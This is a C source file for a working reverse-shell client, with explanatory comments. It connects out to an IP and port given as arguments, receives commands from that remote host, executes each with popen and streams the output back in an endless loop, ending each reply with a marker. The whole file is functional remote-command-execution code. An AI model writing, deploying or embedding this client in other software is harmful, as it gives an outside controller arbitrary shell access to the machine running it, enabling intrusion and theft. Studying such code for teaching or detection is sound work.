#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>

#define BUFFER_SIZE 1024 // Size of the buffer used for sending/receiving data

int main(int argc, char *argv[]) {

    //// Check if IP and port are provided
    if (argc != 3) {
        printf("Usage: %s <server_ip> <port>\n", argv[0]);
        return 1;
    }

    int sock_fd; // Storing the socket identifier
    struct sockaddr_in server_addr; // IPv4 server address structure (IP + port)

    // Create TCP socket
    sock_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (sock_fd == -1) {
        perror("Socket creation failed");
        return 1;
    }

    // Setup server address
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(atoi(argv[2])); // Convert port string to int and transform to network byte order

    // Converts the IP string to binary and check if conversion failed or IP is invalid
    if (inet_pton(AF_INET, argv[1], &server_addr.sin_addr) <= 0) {
        printf("Invalid IP address!\n");
        close(sock_fd);
        return 1;
    }

    // Connect the client socket to the server address and port specified
    if (connect(sock_fd, (struct sockaddr*)&server_addr, sizeof(server_addr)) == -1) {
        perror("Connection failed");
        close(sock_fd);
        return 1;
    }

    char buffer[BUFFER_SIZE];

    // Infinite loop to receive commands from the server, execute them,
    // send back the command output, and repeat until disconnected
    while (1) {

        // Clear the buffer before receiving new data
        memset(buffer, 0, BUFFER_SIZE);

        int bytes_received = recv(sock_fd, buffer, BUFFER_SIZE - 1, 0); // Store the number of bytes actually received from the server

        if (bytes_received <= 0) {
            printf("Server disconnected.\n");
            break;
        }

        buffer[bytes_received] = '\0';  // This ensures the received data is treated as a valid C-style string

        // Ignore empty commands
        if (strlen(buffer) == 0) continue;

        // Execute the received command
        FILE *fp = popen(buffer, "r");

        if (fp == NULL) {
            char *err_msg = "Error: Failed to run command\n";
            send(sock_fd, err_msg, strlen(err_msg), 0); // Send the error message to the connected peer through the socket
        } else {

            char output[BUFFER_SIZE];

            while (fgets(output, BUFFER_SIZE, fp) != NULL) { // Read the command's output line by line
                if (send(sock_fd, output, strlen(output), 0) <= 0) { // Send it to the server via the socket
                    break;
                }
            }

            pclose(fp); // Close the pipe
        }

        // End marker (newline added)
        char *end_marker = "***\n";
        send(sock_fd, end_marker, strlen(end_marker), 0);
    }

    close(sock_fd);
    return 0;
}
